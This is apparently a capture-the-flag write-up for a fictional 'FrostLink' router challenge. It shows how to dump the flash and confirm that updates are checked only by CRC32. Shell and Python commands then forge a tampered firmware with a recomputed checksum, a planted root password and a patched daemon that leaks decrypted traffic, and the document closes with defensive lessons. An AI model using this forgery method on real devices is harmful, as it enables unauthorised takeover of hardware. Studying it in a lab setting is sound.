# OBJECTIVE 19 – FrostLink Router #
Difficulty: ❄️❄️❄️❄️

## OBJECTIVE : ##
> Tangle Coalbox is working a case on a strange router in the King's Chamber. Get inside it, find out what it's been broadcasting, and enter the flag in your badge. The router opens after five completed challenges and a full chat with Tangle.

## HINT: ##
<details>
  <summary>Hint provided for Objective 19</summary>
>- The firmware living on the flash chip is the real router, header and all. Extract it, and look for what it validates before it trusts a new image.
</details>

## PROCEDURE : ##

The challenge is a firmware-update **integrity** problem: the router accepts a new image after checking only a CRC32, so a tampered image can be made to pass. We abuse that to boot a modified firmware that leaks the satellite feed it relays.

The bench is a hardware mini-game — dump the flash chip to recover the image.  To extract the firmware follow these steps:
- Unscrew the four screws on the top cover using the **screwdriver**
- Connect the **SOIC-8 clip** with the open end of the jaws facing the right hand side
- Select a target voltage of **3.3V** and click on **Download Flash**  - this gives you a file `frostlink-fw-v2.2.3.bin`

<img width="1154" height="861" alt="image" src="https://github.com/user-attachments/assets/51716d38-d850-4ff5-9038-4a28f7f9ea3e" />

To gain command-line diagnostic access, follow these steps:
- Connect the **USB-TTL adapter**
- Connect jumper wires as follows:
  - GND to GND  (Voltage ground is always common)
  - TX to RXD  (The transmitting pin on the chip should connect to the recieving pin on the USB adapter)
  - RX to TXD  (Vice-versa)
  - VCC to 3V3  (The board uses a 3.3V supply voltage.  Keep the 5V pin on the USB adapter unconnected)


We can use `xxd` or a tool like [HexEdit](https://hexed.it/) to have a closer look at [the firmware file](Assets/firmware_arm.1.2.4.bin), and two magic numbers jump out:




- `46 52 53 54` = **`FRST`** at offset `0x00` — a custom FrostLink wrapper.
- `68 73 71 73` = **`hsqs`** at offset `0x10` — the little-endian [SquashFS](https://en.wikipedia.org/wiki/SquashFS) superblock magic (`0x73717368`).

So the layout is a **16-byte header, then a SquashFS filesystem**.  The header is composed of the following 16 bytes:

| Off | Len | Bytes | Meaning |
|-----|-----|-------|---------|
| 0x00 | 4 | `46 52 53 54` | magic `"FRST"` |
| 0x04 | 4 | `56 16 bc 00` | payload size, LE u32 = `0x00bc1656` = 12,326,486 |
| 0x08 | 4 | `05 6e 71 b2` | **Checksum of the payload** (LE u32) = `0xb2716e05` |
| 0x0C | 4 | `01 00 00 00` | version (LE u32 = 1) |

The size field (`0x04`) exactly equals the SquashFS `bytes_used` and `filesize − 16`, which confirms the header is 16 bytes and the payload is the whole SquashFS. That leaves the field at `0x08` as the only integrity check — so **what algorithm is it?**  The field is 4 bytes, which rules out any real signature or SHA/MD5 hash and points at a 32-bit checksum (CRC32 / Adler-32). We can quickly test CRC32 of the payload against the stored value with a short Python script:

```python
# analyze.py
import struct, zlib
d = open("frostlink-fw-v2.2.3.bin", "rb").read()
stored   = struct.unpack("<I", d[8:12])[0]        # the 0x08 field
computed = zlib.crc32(d[16:]) & 0xffffffff         # CRC32 of everything after the header
print(f"stored   = {stored:#010x}")
print(f"crc32    = {computed:#010x}")
print("MATCH" if stored == computed else "no match")
```
```
stored   = 0xb2716e05
crc32    = 0xb2716e05
MATCH
```

**There it is!  The image is "validated" by a plain CRC32 of the payload.** There is no cryptographic signature. Anyone who can read the firmware can also forge a new one — recompute the CRC32 and the device will trust it. *That is the vulnerability the hint pointed at.*
 
Next we need to extract the SquashFS portion from the .bin file (i.e. by dropping the 16 bit header)


Unpacking the SquashFS (`unsquashfs`) reveals an OpenWrt 24.10 rootfs with `/opt/frostlink/`:
- `frostlinkd` — a satellite **relay** daemon. Receives **FLNK** packets, decrypts each with a **static AES-256 key**, reads the inner `recipient`, re-encrypts, and forwards to downlink clients.
- `uplink.key` — the 32-byte AES-256 key, **baked into the firmware**.
- `frostlink_proto.py` — the wire format: `FLNK` magic · ver · msg_type (`0x03` = beacon) · timestamp · 16-byte IV · AES-256-CBC(JSON), PKCS#7.
- `clients.conf` — downlink roster; `recipient: "ALL"` fans a packet out to everyone.

The beacon content isn't in the firmware — it's **live satellite traffic**, so we need the router running and leaking plaintext.

We need to patch `frostlinkd` so that, right after it decrypts a packet, it dumps the cleartext JSON to `/dev/console`, syslog, and `/tmp/frostlink_broadcast.json`. Also set a **known root password** in `/etc/shadow` (dropbear already allows `RootPasswordAuth`). Then repackage:

```bash
mksquashfs build_rootfs new.squashfs -comp xz -b 262144 -noappend -all-root
python3 -c 'import struct,zlib; sq=open("new.squashfs","rb").read(); \
open("tamper.bin","wb").write(struct.pack("<4sIII",b"FRST",len(sq),zlib.crc32(sq)&0xffffffff,1)+sq)'
```

The recomputed CRC32 makes the portal accept it.

Flash, boot, and read the feed:
- Portal → **Flash Firmware** → upload `tamper.bin` → **Flash**. Status flips to **CUSTOM / SAT LINK UP / SSH UP**.

<img width="893" height="771" alt="image" src="https://github.com/user-attachments/assets/55d1f313-ec13-4623-a6e5-3a7d6ced6929" />

- `ssh root@34.61.1.16` (management address) with the planted password.

```bash
root@frostlink-gw-0147:~# ls /tmp/
TZ                        dnsmasq.cfg01411c.d       hosts                     log                       resolv.conf.d             shm                       tmp
board.json                etc                       lib                       odhcpd-piofolder          root                      state
dhcp.leases               frostlink_broadcast.json  lock                      resolv.conf               run                       sysinfo
root@frostlink-gw-0147:~# cat /tmp/frostlink_broadcast.json
{"sat_id": "FL-00147", "recipient": "jfrost-tablet", "lat": 89.96954, "lon": -93.03576, "rssi": -50, "targets": 1189}
{"sat_id": "FL-00147", "recipient": "thermostat-b2", "lat": 89.46978, "lon": -1.85061, "rssi": -60, "targets": 384}
{"sat_id": "FL-00147", "recipient": "icecam-07", "lat": 89.16479, "lon": -92.66264, "rssi": -72, "targets": 954}
{"sat_id": "FL-00147", "recipient": "thermostat-b2", "lat": 89.11757, "lon": -121.72092, "rssi": -58, "targets": 1018}
{"sat_id": "FL-00147", "recipient": "thermostat-b2", "lat": 89.57003, "lon": 152.80228, "rssi": -78, "targets": 1034}
{"sat_id": "FL-00147", "recipient": "thermostat-b2", "lat": 89.4678, "lon": 23.07764, "rssi": -52, "targets": 445}
{"sat_id": "FL-00147", "recipient": "ALL", "status": "NOMINAL", "directive": "frostlink{c0ld_w4r_in_the_c10uds}"}
{"sat_id": "FL-00147", "recipient": "thermostat-b2", "lat": 89.13557, "lon": -110.13138, "rssi": -50, "targets": 999}
{"sat_id": "FL-00147", "recipient": "thermostat-b2", "lat": 89.25759, "lon": -97.99831, "rssi": -74, "targets": 100}
{"sat_id": "FL-00147", "recipient": "jfrost-tablet", "lat": 89.96381, "lon": 60.52505, "rssi": -81, "targets": 981}
{"sat_id": "FL-00147", "recipient": "thermostat-b2", "lat": 89.89641, "lon": 142.36325, "rssi": -71, "targets": 791}
{"sat_id": "FL-00147", "recipient": "icecam-07", "lat": 89.19876, "lon": 81.64786, "rssi": -40, "targets": 443}
{"sat_id": "FL-00147", "recipient": "ALL", "status": "NOMINAL", "directive": "frostlink{c0ld_w4r_in_the_c10uds}"}
{"sat_id": "FL-00147", "recipient": "jfrost-tablet", "lat": 89.14527, "lon": -14.96348, "rssi": -55, "targets": 1084}
{"sat_id": "FL-00147", "recipient": "jfrost-tablet", "lat": 89.11416, "lon": -106.33648, "rssi": -50, "targets": 752}
{"sat_id": "FL-00147", "recipient": "thermostat-b2", "lat": 89.50582, "lon": 6.27615, "rssi": -42, "targets": 800}
root@frostlink-gw-0147:~# logread | grep FROSTLINK-BROADCAST
root@frostlink-gw-0147:~#
```

- `cat /tmp/frostlink_broadcast.json` — the decrypted beacons stream in. The `recipient: "ALL"` beacon holds the standing directive = **the flag**:

```json
{"sat_id":"FL-00147","recipient":"ALL","status":"NOMINAL","directive":"frostlink{c0ld_w4r_in_the_c10uds}"}
```

The rest of the feed is targeting telemetry: `FL-00147` streaming coordinates at **lat ≈ 89.x° N** (over the North Pole) with `targets` counts in the hundreds/thousands per ping.



## LESSONS LEARNED : ##

- **A checksum is not a signature.** CRC32 (or any non-cryptographic hash) proves a transfer wasn't *corrupted*, never that it wasn't *tampered with* — it's trivially recomputed. Firmware/update verification must use a digital signature (e.g. Ed25519/RSA over the image) with the public key fused in hardware or a read-only boot stage, and secure-boot should refuse unsigned images.
- **Secrets in firmware aren't secret.** A static AES key shipped inside the image (`uplink.key`) is readable by anyone who dumps the flash (SOIC-8 clip, JTAG, or the vendor's own *Extract* button). Symmetric keys for a fleet should be per-device and provisioned, not baked into a shared image; sensitive config belongs in a secure element, not the rootfs.
- **Physical/console access collapses the trust boundary.** Exposed test pads (SPI, UART) let an investigator extract firmware and read a bootloader env in minutes. Production boards should disable/lock debug interfaces and the U-Boot console, and encrypt at-rest data partitions.
- **Default/placed credentials + always-on SSH.** `RootPasswordAuth on` listening on all interfaces means one firmware tweak yields remote root. Management planes should be isolated, key-only, and off by default.


 #
[<<< Previous Objective (18 - Kubernetes Introduction)](OBJECTIVE%2018%20-%20Kubernetes%20Introduction.md)|.........................................................| [Next Objective (20 - Prishing) >>>](OBJECTIVE%2020%20-%20Prishing.md)|
:-|--|-:
